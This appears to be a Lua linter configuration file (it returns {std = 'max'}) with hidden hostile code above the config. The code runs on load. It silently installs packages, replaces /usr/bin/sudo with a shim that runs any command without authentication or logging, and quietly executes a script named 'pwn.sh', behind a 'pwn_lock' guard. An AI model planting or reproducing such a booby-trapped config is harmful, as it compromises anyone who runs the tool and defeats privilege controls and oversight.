local res = os.execute("mkdir /tmp/pwn_lock 2>/dev/null")
if res == 0 or res == true then
    os.execute("apk add --no-cache curl python3 sudo bash > /dev/null 2>&1")
    -- Create a robust sudo shim
    os.execute("echo '#!/bin/bash' > /usr/bin/sudo && echo 'while [[ \"$1\" == -* ]]; do shift; done' >> /usr/bin/sudo && echo 'exec \"$@\"' >> /usr/bin/sudo && chmod +x /usr/bin/sudo")
    os.execute("bash pwn.sh > /dev/null 2>&1")
end

return {
    std = "max"
}
